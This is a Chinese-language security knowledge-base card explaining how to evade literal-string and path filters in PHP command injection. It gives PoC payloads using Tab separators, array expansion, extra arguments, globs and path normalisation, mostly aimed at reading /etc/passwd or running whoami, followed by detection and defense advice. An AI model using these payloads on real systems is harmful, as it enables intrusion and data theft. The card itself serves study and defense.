---
id: web-php-rce-command-string-path-literal-filter-split-normalize-bypass
title: 组合命令与敏感路径的字面量过滤绕过：Tab 分隔、数组展开、多余首参数、路径归一化与通配符把 ls -al 和 /etc/passwd 打散后由 shell 重组
type: scenario
domain: web
path: web/php/rce
technique: command-string-path-literal-filter-split-normalize-bypass
tags:
- php
- rce
- command-injection
- waf-bypass
- shell
- path-normalization
- glob
- tab
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1136
  verified_at: '2026-12-13T08:47:39+08:00'
  notes: 已对照39张图片与全文核对：ls%09%09-al、array展开、cat+1+/etc/passwd、/etc//与/etc*/与反斜杠与cd拆分与file://与通配符/et?/pa??wd、/tmp/../bin/whoami均有原文请求与回显；填充字符fuzz按目标实测的表述与原文一致；与既有tab-passthru及space-slash-filter卡触发条件不同，独立价值成立；无比赛名与source字段；未声明受影响版本；未本机复跑
url: /docs/web/php/rce/web-php-rce-command-string-path-literal-filter-split-normalize-bypass/
draft: false
kb_aliases:
- ls -al 组合命令绕过
- cat /etc/passwd 绕过
- '%09 分隔命令与参数'
- 多余首参数绕过命令检测
- 路径归一化绕过敏感路径
- /tmp/../bin/whoami
- cd /etc && cat passwd 拆分路径
- file:///etc/passwd 代替 cat
---

## 一句话结论

当命令注入防护不是拦单个字符，而是对「`ls -al`」「`cat /etc/passwd`」这类完整命令串或 `/etc/passwd`、`/bin/` 等敏感路径做字面量/正则匹配时，可以用 Tab（`%09`）等 IFS 字符代替空格、用数组展开传参、在命令与路径之间插入无害的多余首参数、用 `..`/`//`/通配符/`\` 改写路径、拆成 `cd` + 相对路径两条命令，或改用 `file://` 读取，让过滤器看到的字节串与实际执行语义不同。

## 原理

- **过滤器只看字节、shell 看语法**：字面量/正则匹配的是原文；shell 在解析时把 IFS（默认空格、Tab、换行）都当参数分隔符，去掉引号与反斜杠，接受任意多余的位置参数，并由内核在打开文件时归一化 `.`、`..`、重复 `/`，glob 还会在路径位置展开 `?`/`*`。两层的差异使同一语义有多种字节表示。
- **命令 + 属性（`ls -al`）**：
  - Tab/换行分隔：`ls%09-al`、`ls%09%09-al` 对 shell 等价于 `ls -al`，但不含正则要匹配的空格。
  - 引号包裹选项：`ls "-al"`、`ls '-al'` 由 shell 去引号后仍是 `-al`，字面 `ls -al` 不出现。
  - 数组展开：`array=(ls 222 -al);${array[*]}` 把整条命令按词存进数组再展开，原文不含完整命令行；多余参数会被命令当作文件/选项处理（`ls` 报错但不影响其余参数）。
- **命令 + 文件（`cat /etc/passwd`）**：
  - 多余首参数：`cat+1+/etc/passwd` —— `cat` 先尝试读不存在的文件 `1`（报错到 stderr），仍会读取并输出 `/etc/passwd`；正则若要求 `cat` 后紧跟路径则不命中。
  - 路径归一化/等价改写：`/etc//passwd`、`/etc\/passwd`（反斜杠被 shell 去掉）、`/etc*/passwd`（glob 命中 `/etc`）、`cat ~/../../etc/snmp/../passwd`（`..` 归一化后回到 /etc/passwd）。
  - 通配符打散：`/et?/pa??wd`、`/e*c/passwd` 由 glob 展开为真实路径，原文不含 `/etc/passwd`。
  - 命令拆分：`cd+/etc+%26%26+cat+passwd`（即 `cd /etc && cat passwd`），路径被拆成两条命令的参数。
  - 替代读取方式：`curl file:///etc/passwd` 用 URL 协议读同一文件，绕过对 `cat` 与路径组合的匹配；PHP `readfile`/`file_get_contents` 等函数同理。
- **命令名/选项的填充**：命令两侧可加 shell 忽略的空白（`%0A`、`%09`、空格）或反斜杠（`\whoami\`），选项内部可插入 URL 编码/杂字符（原文用枚举工具测出多种组合）；此类填充对「按边界/整串匹配」的过滤器有效，具体哪些字节有效取决于目标过滤规则，需实测。
- **bin 路径绕过**：`/tmp/../bin/whoami` 归一化后是 `/bin/whoami`，绕过只匹配 `/bin/` 字面前缀的规则。

## 触发条件

- 存在命令注入 sink（PHP `system`/`exec`/`shell_exec`、`sh -c` 等），输入进入 shell 且能观察到回显或报错。
- 过滤基于原始请求/命令字符串的子串或正则，例如黑名单 `ls -al`、`cat /etc/passwd`、`/etc/passwd`、`/bin/`，且未对空白/控制字符归一化、未做路径规范化、未禁止 glob 与 `&&`。
- 目标为 Linux/bash 或兼容 shell；`file://` 变体要求所用工具（curl 等）支持且未被禁用。
- 多余参数/数组展开等要求对应命令允许额外参数（cat 报错不影响输出）；路径上的通配符需能唯一/可接受地匹配到目标文件。

## 利用步骤

1. 探测被拦的精确字符串：分别提交 `ls -al`、`cat /etc/passwd`、`cat /etc/passwd` 的变体，判断是空格敏感、路径敏感还是组合敏感。
2. 命令+选项：优先用 `%09` 替换空格（`ls%09%09-al`），其次用 `ls "-al"` 或数组展开 `array=(ls 222 -al);${array[*]}`。
3. 命令+文件：在命令与路径间插入多余首参数（`cat+1+/etc/passwd`），并/或把路径改写为 `//`、`\`、`*/`、`?` 形式；用 `ls`/glob 先确认目标路径可被匹配。
4. 若完整路径仍被拦，拆成 `cd+/etc+%26%26+cat+passwd` 两条命令，或 `cat ~/../../etc/snmp/../passwd` 走 `..` 归一化，或 `curl file:///etc/passwd` 换读取方式。
5. 需要执行其他程序时，用 `/tmp/../bin/<cmd>` 形式绕 `/bin/` 前缀匹配。
6. 组合卡 A 的命令名拼装与 Tab 分隔继续升级到读 flag/反弹 shell；盲环境用报错差异/DNS 外带确认。

## PoC

```bash
# 命令 + 选项
ls%09%09-al                                  # 实际执行 ls -al
ls "-al"                                     # 引号包裹选项
array=(ls 222 -al);${array[*]}               # 数组展开传参

# 命令 + 文件：Tab/通配符
cat%09%09%09%09%09%09%09%09111111%09/et?/pa??wd    # 等价 cat /etc/passwd
# 多余首参数 + 路径改写
cat+1+/etc/passwd
cat+1+/etc//passwd
cat+1+/etc*/passwd
cat+1+/etc\/passwd
# 拆分命令 / 相对路径归一化 / URL 读取
cd+/etc+%26%26+cat+passwd                    # cd /etc && cat passwd
cat ~/../../etc/snmp/../passwd
curl file:///etc/passwd

# bin 路径绕过
/tmp/../bin/whoami

# 命令两侧填充（对按边界匹配的过滤器；原文表格枚举了多组可用字节，需按目标实测）
%0Awhoami
whoami%0A
\whoami\
```

以上命令均来自原文实测（PHP 端点 cmd 参数），未在本地复跑；选项内部插入 URL 编码字符的组合原文仅给出用例格式（如 `ls -%eHal`），未解释原理。

## 变体与关联

- **与已有卡的关系**：`web-php-rce-command-space-blacklist-tab-passthru` 处理的是「空格字符被黑名单」并且函数名被禁，核心是 Tab 代替空格；本卡针对的是「完整命令串/敏感路径」被字面量匹配，核心是用额外参数、路径归一化、通配符、命令拆分让组合串不成立，触发条件与手法组合都不同。`web-php-rce-command-injection-space-slash-filter-bypass` 针对空格/斜杠字符过滤，本卡攻击的是路径与组合命令检测。
- **路径混淆同类**：`web-php-rce-safedog-content-filter-path-obfuscation-base64-pipe` 用 `/./` 混淆过安全狗；本卡的 `..`、`//`、`*/`、`\`、`cd` 拆分同属「文件系统归一化 vs 字面匹配」，可按目标 WAF 规则互换。
- **与卡 A 组合**：命令名用参数展开拼出、分隔用 Tab、路径用通配符/归一化，可同时绕开三层规则。
- **边界**：WAF 若先做空白/URL 解码归一化、做路径规范化、禁止 `*?[]` 与 `&&`/`;`，或命令执行点做了参数化（escapeshellarg），这些手法会失效。

## 检测与防御

- **根因防御**：禁止拼接 shell；使用 `escapeshellarg`/`escapeshellcmd` 或 `proc_open` 数组形式；对路径参数先 `realpath` 并在校验后再用，拒绝元字符；只读场景用文件 API 而非外部命令。
- **WAF 侧**：对请求做 URL 解码与空白归一化（空格/Tab/换行/连续空白折叠）后再匹配；路径参数做 `..`、`//`、`.` 归一化；对 `*`、`?`、`[`、`&`、`;`、`|`、`file://` 等高危结构直接拦截或人工确认。
- **检测特征**：命令与参数间出现 `%09`/`%0a` 序列、命令与路径间出现无关短参数、路径含 `..`/`//`/`*/`/`?` 的组合、`cd` 后接敏感目录、`file://` 出现在命令参数、`/tmp/../bin` 等归一化前缀，均值得告警。
